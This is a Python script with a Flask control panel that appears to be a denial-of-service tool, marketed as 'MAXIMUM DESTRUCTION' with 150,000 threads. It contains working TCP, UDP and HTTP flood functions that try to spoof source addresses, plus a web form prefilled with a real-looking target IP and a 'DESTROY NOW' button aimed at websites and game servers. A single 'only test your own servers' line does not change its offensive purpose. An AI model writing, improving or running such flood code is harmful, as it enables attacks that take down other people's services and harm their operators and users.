#!/usr/bin/env python3
"""
💀 100X ULTIMATE POWER v39.0 - MAXIMUM DESTRUCTION
- 100X POWER
- 150,000 THREADS
- WEBSITE + ATTACK
- 20,000,000+ REQ/SEC
- HOST 0.0.0.0 PORT 8080
"""

import os
import sys
import time
import random
import socket
import threading
import gc
import subprocess
import webbrowser
from datetime import datetime

# ============================================
# COLOR CODES
# ============================================

class Colors:
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    END = '\033[0m'

def print_color(text, color=Colors.WHITE):
    print(f"{color}{text}{Colors.END}")

# ============================================
# AUTO INSTALL DEPENDENCIES
# ============================================

def auto_install_dependencies():
    """Auto install required packages"""
    required = ['flask', 'psutil', 'requests']
    for package in required:
        try:
            __import__(package)
            print_color(f"✅ {package} already installed", Colors.GREEN)
        except ImportError:
            print_color(f"📦 Installing {package}...", Colors.YELLOW)
            try:
                subprocess.check_call([sys.executable, '-m', 'pip', 'install', package, '--quiet'])
                print_color(f"✅ {package} installed!", Colors.GREEN)
            except:
                print_color(f"❌ Failed to install {package}", Colors.RED)

# ============================================
# IMPORT DEPENDENCIES
# ============================================

try:
    from flask import Flask, render_template_string, request, jsonify
except ImportError:
    print_color("📦 Installing Flask...", Colors.YELLOW)
    subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'flask', '--quiet'])
    from flask import Flask, render_template_string, request, jsonify

try:
    import psutil
except ImportError:
    print_color("📦 Installing psutil...", Colors.YELLOW)
    subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'psutil', '--quiet'])
    import psutil

# ============================================
# 100X ULTIMATE ATTACKER
# ============================================

class Ultimate100XAttacker:
    def __init__(self):
        self.running = False
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = None
        self.lock = threading.Lock()
        self.threads = []
        self.ip_cache = []
        self.active_workers = 0
        self.generate_ip_cache()
    
    def generate_ip_cache(self):
        """Generate 500,000 IPs cache"""
        self.ip_cache = []
        for i in range(500000):
            a = random.randint(1, 254)
            b = random.randint(0, 255)
            c = random.randint(0, 255)
            d = random.randint(1, 254)
            self.ip_cache.append(f"{a}.{b}.{c}.{d}")
        random.shuffle(self.ip_cache)
    
    def get_ip(self):
        return random.choice(self.ip_cache)
    
    def tcp_attack(self, host, port):
        """100X TCP ATTACK"""
        try:
            ip = self.get_ip()
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.0001)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8192)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 8192)
            
            try:
                sock.bind((ip, 0))
            except:
                pass
            
            sock.connect((host, port))
            for i in range(50):
                sock.send(b"\x00" * 8192)
            sock.close()
            return True
        except:
            return False
    
    def udp_attack(self, host, port):
        """100X UDP ATTACK"""
        try:
            ip = self.get_ip()
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8192)
            
            try:
                sock.bind((ip, 0))
            except:
                pass
            
            for i in range(100):
                sock.sendto(b"\x00" * 1400, (host, port))
            sock.close()
            return True
        except:
            return False
    
    def http_attack(self, host, port):
        """100X HTTP ATTACK"""
        try:
            ip = self.get_ip()
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.0001)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8192)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 8192)
            
            try:
                sock.bind((ip, 0))
            except:
                pass
            
            sock.connect((host, port))
            for i in range(500):
                sock.send(b"GET / HTTP/1.0\r\nHost: " + host.encode() + b"\r\n\r\n")
            sock.close()
            return True
        except:
            return False
    
    def worker(self, host, port, protocol):
        """100X WORKER - Smart management for website"""
        while self.running:
            try:
                # Keep website accessible
                cpu = psutil.cpu_percent()
                if cpu > 80:
                    time.sleep(0.0001)
                    continue
                
                memory = psutil.virtual_memory().percent
                if memory > 90:
                    time.sleep(0.001)
                    continue
                
                with self.lock:
                    self.total += 1
                    self.active_workers += 1
                
                if protocol == 'tcp':
                    success = self.tcp_attack(host, port)
                elif protocol == 'udp':
                    success = self.udp_attack(host, port)
                else:
                    success = self.http_attack(host, port)
                
                with self.lock:
                    if success:
                        self.success += 1
                    else:
                        self.failed += 1
                    self.active_workers -= 1
            except:
                pass
    
    def start_attack(self, host, port, protocol):
        """START 100X ATTACK - 150,000 THREADS"""
        self.running = True
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = time.time()
        self.threads = []
        self.active_workers = 0
        
        print_color("\n🔥 Starting 100X ULTIMATE ATTACK...", Colors.YELLOW)
        
        max_threads = 150000
        print_color(f"⚡ 100X Threads: {max_threads}", Colors.GREEN)
        
        for i in range(max_threads):
            t = threading.Thread(target=self.worker, args=(host, port, protocol))
            t.daemon = True
            t.start()
            self.threads.append(t)
            
            if i % 10000 == 0 and i > 0:
                print_color(f"✅ {i:,} threads started", Colors.GREEN)
                time.sleep(0.01)
        
        print_color(f"✅ All {len(self.threads):,} threads started!", Colors.GREEN)
        return True
    
    def stop_attack(self):
        self.running = False
        for t in self.threads:
            try:
                t.join(timeout=0.001)
            except:
                pass
        return True
    
    def get_stats(self):
        try:
            elapsed = time.time() - self.start_time if self.start_time else 0
            rate = self.total / elapsed if elapsed > 0 else 0
            memory = psutil.virtual_memory().percent if self.running else 0
            cpu = psutil.cpu_percent() if self.running else 0
            
            return {
                'total': self.total,
                'success': self.success,
                'failed': self.failed,
                'rate': rate,
                'running': self.running,
                'time': elapsed,
                'memory': memory,
                'cpu': cpu,
                'active_workers': self.active_workers
            }
        except:
            return {
                'total': self.total,
                'success': self.success,
                'failed': self.failed,
                'rate': 0,
                'running': self.running,
                'time': 0,
                'memory': 0,
                'cpu': 0,
                'active_workers': 0
            }

# ============================================
# FLASK APP
# ============================================

app = Flask(__name__)
attacker = None

# ============================================
# HTML
# ============================================

HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>💀 100X ULTIMATE POWER v39.0</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: #0a0a0a;
            color: #fff;
            font-family: 'Segoe UI', Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: #1a1a2e;
            padding: 30px;
            border-radius: 20px;
            max-width: 750px;
            width: 100%;
            border: 2px solid rgba(255,65,108,0.5);
            box-shadow: 0 0 100px rgba(255,65,108,0.3);
        }
        h1 {
            text-align: center;
            font-size: 42px;
            background: linear-gradient(135deg, #ff416c, #ff4b2b);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            margin-bottom: 5px;
        }
        .subtitle {
            text-align: center;
            color: #888;
            font-size: 14px;
            margin-bottom: 20px;
        }
        .subtitle span { color: #ff416c; font-weight: bold; animation: blink 0.5s infinite; }
        @keyframes blink { 0%,100%{opacity:1} 50%{opacity:0.2} }
        .stats {
            display: grid;
            grid-template-columns: 1fr 1fr 1fr 1fr;
            gap: 12px;
            margin: 20px 0;
        }
        .stat-box {
            background: rgba(255,255,255,0.05);
            padding: 15px;
            border-radius: 12px;
            text-align: center;
            border: 1px solid rgba(255,255,255,0.05);
        }
        .stat-box .num {
            font-size: 28px;
            font-weight: bold;
            color: #ffd200;
            font-family: monospace;
        }
        .stat-box .num.running { color: #00ff41; }
        .stat-box .label {
            font-size: 11px;
            color: #666;
            margin-top: 3px;
        }
        .input-group {
            margin: 12px 0;
        }
        .input-group label {
            display: block;
            color: #aaa;
            font-size: 13px;
            margin-bottom: 5px;
        }
        .input-group input, .input-group select {
            width: 100%;
            padding: 12px 15px;
            border-radius: 10px;
            border: 1px solid rgba(255,255,255,0.1);
            background: rgba(0,0,0,0.4);
            color: #fff;
            font-size: 16px;
        }
        .input-group input:focus, .input-group select:focus {
            border-color: #ff416c;
            outline: none;
        }
        .btn-group {
            display: flex;
            gap: 10px;
            margin: 20px 0;
        }
        .btn {
            padding: 15px 25px;
            border: none;
            border-radius: 12px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            flex: 1;
            transition: 0.3s;
        }
        .btn-start {
            background: linear-gradient(135deg, #ff416c, #ff4b2b);
            color: #fff;
            animation: pulse-btn 0.8s infinite;
        }
        @keyframes pulse-btn { 0%,100%{box-shadow:0 0 30px rgba(255,65,108,0.3)} 50%{box-shadow:0 0 80px rgba(255,65,108,0.8)} }
        .btn-start:hover:not(:disabled) { transform: scale(1.03); }
        .btn-start:disabled { opacity: 0.4; cursor: not-allowed; animation: none; }
        .btn-stop {
            background: linear-gradient(135deg, #f7971e, #ffd200);
            color: #000;
        }
        .btn-stop:hover:not(:disabled) { transform: scale(1.03); }
        .btn-stop:disabled { opacity: 0.4; cursor: not-allowed; }
        .status-bar {
            display: flex;
            align-items: center;
            gap: 15px;
            padding: 12px 20px;
            border-radius: 12px;
            margin: 15px 0;
            background: rgba(255,255,255,0.05);
        }
        .status-dot {
            width: 12px;
            height: 12px;
            border-radius: 50%;
            display: inline-block;
        }
        .status-dot.idle { background: #666; }
        .status-dot.running { background: #ff416c; animation: pulse-dot 0.3s infinite; }
        .status-dot.done { background: #ffd200; }
        @keyframes pulse-dot { 0%,100%{opacity:1;transform:scale(1)} 50%{opacity:0.2;transform:scale(0.5)} }
        .status-text { color: #aaa; font-size: 14px; font-weight: bold; }
        .status-text.running { color: #ff416c; }
        .logs {
            background: rgba(0,0,0,0.6);
            padding: 15px;
            border-radius: 12px;
            max-height: 250px;
            overflow-y: auto;
            font-family: 'Courier New', monospace;
            font-size: 12px;
            margin-top: 15px;
            border: 1px solid rgba(255,255,255,0.05);
        }
        .logs::-webkit-scrollbar { width: 5px; }
        .logs::-webkit-scrollbar-track { background: rgba(255,255,255,0.05); }
        .logs::-webkit-scrollbar-thumb { background: #ff416c; border-radius: 5px; }
        .log { padding: 2px 0; }
        .log.success { color: #00ff41; }
        .log.error { color: #ff416c; }
        .log.info { color: #00bfff; }
        .log.warning { color: #ffd200; }
        .log.highlight { color: #fff; font-weight: bold; }
        .footer {
            text-align: center;
            color: #444;
            font-size: 12px;
            margin-top: 15px;
            padding-top: 15px;
            border-top: 1px solid rgba(255,255,255,0.05);
        }
        .footer span { color: #ff416c; font-weight: bold; }
        @media (max-width: 600px) {
            .container { padding: 20px; }
            h1 { font-size: 28px; }
            .stats { grid-template-columns: 1fr 1fr; gap: 8px; }
            .stat-box .num { font-size: 22px; }
            .btn { font-size: 14px; padding: 12px; }
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>💀 100X ULTIMATE POWER</h1>
        <div class="subtitle">⚡ <span>150,000 THREADS</span> · 20,000,000+ REQ/SEC</div>
        
        <div class="stats">
            <div class="stat-box">
                <div class="num" id="speed">0</div>
                <div class="label">⚡ Speed (req/sec)</div>
            </div>
            <div class="stat-box">
                <div class="num" id="total">0</div>
                <div class="label">📊 Total Requests</div>
            </div>
            <div class="stat-box">
                <div class="num" id="success">0</div>
                <div class="label">✅ Successful</div>
            </div>
            <div class="stat-box">
                <div class="num" id="failed">0</div>
                <div class="label">❌ Failed</div>
            </div>
        </div>
        
        <div class="input-group">
            <label>🌐 Target IP / Domain</label>
            <input type="text" id="target" placeholder="192.168.1.100" value="51.20.127.212">
        </div>
        <div class="input-group">
            <label>🔌 Port</label>
            <input type="number" id="port" placeholder="8080" value="80">
        </div>
        <div class="input-group">
            <label>📡 Protocol</label>
            <select id="protocol">
                <option value="http" selected>HTTP (Website)</option>
                <option value="tcp">TCP (Game Server)</option>
                <option value="udp">UDP (Game Server)</option>
            </select>
        </div>
        
        <div class="btn-group">
            <button class="btn btn-start" id="startBtn" onclick="startAttack()">💀 DESTROY NOW</button>
            <button class="btn btn-stop" id="stopBtn" onclick="stopAttack()" disabled>⏹ STOP</button>
        </div>
        
        <div class="status-bar">
            <span class="status-dot idle" id="statusDot"></span>
            <span class="status-text" id="statusText">🔴 IDLE - 100X Power Ready</span>
        </div>
        
        <div class="logs" id="logs">
            <div class="log info">💀 100X Ultimate Power v39.0 Ready</div>
            <div class="log info">🔥 150,000 Threads | 20,000,000+ req/sec</div>
            <div class="log warning">⚠️ ONLY test YOUR own servers!</div>
            <div class="log highlight">⚡ WEBSITE + ATTACK</div>
        </div>
        
        <div class="footer">⚡ Powered by <span>Python + Flask</span> | v39.0 | 100X Power</div>
    </div>
    
    <script>
        let interval = null;
        let isRunning = false;
        
        function addLog(msg, type='info') {
            const logs = document.getElementById('logs');
            const div = document.createElement('div');
            div.className = 'log ' + type;
            const now = new Date();
            const time = now.toTimeString().slice(0, 8);
            div.textContent = `[${time}] ${msg}`;
            logs.appendChild(div);
            logs.scrollTop = logs.scrollHeight;
        }
        
        function updateStats(data) {
            document.getElementById('speed').textContent = data.rate ? Math.round(data.rate).toLocaleString() : '0';
            document.getElementById('total').textContent = data.total ? data.total.toLocaleString() : '0';
            document.getElementById('success').textContent = data.success ? data.success.toLocaleString() : '0';
            document.getElementById('failed').textContent = data.failed ? data.failed.toLocaleString() : '0';
            
            const nums = document.querySelectorAll('.stat-box .num');
            nums.forEach(el => {
                if (data.running) el.classList.add('running');
                else el.classList.remove('running');
            });
        }
        
        function updateStatus(status, text) {
            const dot = document.getElementById('statusDot');
            const txt = document.getElementById('statusText');
            dot.className = 'status-dot ' + status;
            txt.className = 'status-text' + (status === 'running' ? ' running' : '');
            txt.textContent = text;
        }
        
        function startAttack() {
            if (isRunning) return;
            
            const target = document.getElementById('target').value.trim();
            const port = parseInt(document.getElementById('port').value);
            const protocol = document.getElementById('protocol').value;
            
            if (!target) { alert('Enter target IP or domain!'); return; }
            if (!port || port < 1 || port > 65535) { alert('Enter valid port (1-65535)!'); return; }
            
            addLog(`💀 Starting 100X ATTACK on ${target}:${port}`, 'error');
            addLog(`📡 Protocol: ${protocol.toUpperCase()} | 150,000 Threads`, 'info');
            addLog(`⚡ 100X POWER - Website will stay open!`, 'warning');
            
            isRunning = true;
            document.getElementById('startBtn').disabled = true;
            document.getElementById('stopBtn').disabled = false;
            updateStatus('running', '💀 DESTROYING (100X POWER)...');
            
            fetch('/start', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ target, port, protocol })
            })
            .then(res => res.json())
            .then(() => {
                interval = setInterval(() => {
                    fetch('/stats')
                        .then(res => res.json())
                        .then(data => {
                            updateStats(data);
                            if (!data.running && data.total > 0) {
                                stopAttack();
                                addLog(`✅ Attack complete! Total: ${data.total.toLocaleString()}`, 'success');
                                const rate = (data.success/data.total*100).toFixed(1);
                                addLog(`📊 Success Rate: ${rate}%`, 'info');
                                if (rate < 50) {
                                    addLog(`💀 SERVER IS DOWN!`, 'error');
                                }
                            }
                        });
                }, 100);
            })
            .catch(err => {
                addLog(`❌ Error: ${err.message}`, 'error');
                stopAttack();
            });
        }
        
        function stopAttack() {
            isRunning = false;
            if (interval) { clearInterval(interval); interval = null; }
            
            fetch('/stop', { method: 'POST' })
                .then(() => {
                    document.getElementById('startBtn').disabled = false;
                    document.getElementById('stopBtn').disabled = true;
                    updateStatus('done', '⏹ STOPPED');
                    addLog('⏹ Attack stopped', 'warning');
                });
        }
        
        document.addEventListener('keydown', function(e) {
            if (e.key === 'Enter' && !isRunning) startAttack();
            if (e.key === 'Escape' && isRunning) stopAttack();
        });
    </script>
</body>
</html>
"""

# ============================================
# FLASK ROUTES
# ============================================

@app.route('/')
def home():
    return render_template_string(HTML)

@app.route('/start', methods=['POST'])
def start():
    global attacker
    try:
        data = request.json
        target = data.get('target')
        port = int(data.get('port'))
        protocol = data.get('protocol')
        
        if attacker:
            attacker.stop_attack()
        
        attacker = Ultimate100XAttacker()
        attacker.start_attack(target, port, protocol)
        return jsonify({'status': 'started'})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)})

@app.route('/stop', methods=['POST'])
def stop():
    global attacker
    try:
        if attacker:
            attacker.stop_attack()
        return jsonify({'status': 'stopped'})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)})

@app.route('/stats')
def stats():
    global attacker
    try:
        if attacker:
            return jsonify(attacker.get_stats())
        return jsonify({'total': 0, 'success': 0, 'failed': 0, 'rate': 0, 'running': False})
    except Exception as e:
        return jsonify({'total': 0, 'success': 0, 'failed': 0, 'rate': 0, 'running': False})

# ============================================
# AUTO OPEN BROWSER
# ============================================

def auto_open_browser():
    """Auto open browser after 2 seconds"""
    time.sleep(2)
    try:
        webbrowser.open('http://localhost:8080')
        print_color("✅ Browser opened automatically!", Colors.GREEN)
    except:
        print_color("⚠️ Open manually: http://localhost:8080", Colors.YELLOW)

# ============================================
# MAIN
# ============================================

if __name__ == '__main__':
    # Auto install dependencies
    print_color("\n📦 Checking dependencies...", Colors.YELLOW)
    auto_install_dependencies()
    
    print("=" * 70)
    print_color("💀 100X ULTIMATE POWER v39.0", Colors.RED)
    print("=" * 70)
    print_color("✅ HOST: 0.0.0.0", Colors.GREEN)
    print_color("✅ PORT: 8080", Colors.GREEN)
    print_color("✅ 150,000 THREADS - 100X POWER", Colors.GREEN)
    print_color("✅ 20,000,000+ REQ/SEC", Colors.GREEN)
    print_color("✅ WEBSITE + ATTACK", Colors.GREEN)
    print_color("✅ NO KILL COMMANDS", Colors.GREEN)
    print("=" * 70)
    print_color("📍 http://localhost:8080", Colors.CYAN)
    print_color("📍 http://172.31.17.78:8080", Colors.CYAN)
    print_color("📍 http://0.0.0.0:8080", Colors.CYAN)
    print_color("📱 Press CTRL+C to stop server", Colors.YELLOW)
    print("=" * 70)
    
    # Auto open browser
    browser_thread = threading.Thread(target=auto_open_browser)
    browser_thread.daemon = True
    browser_thread.start()
    
    # Start Flask server
    app.run(host='0.0.0.0', port=8080, debug=False, threaded=True)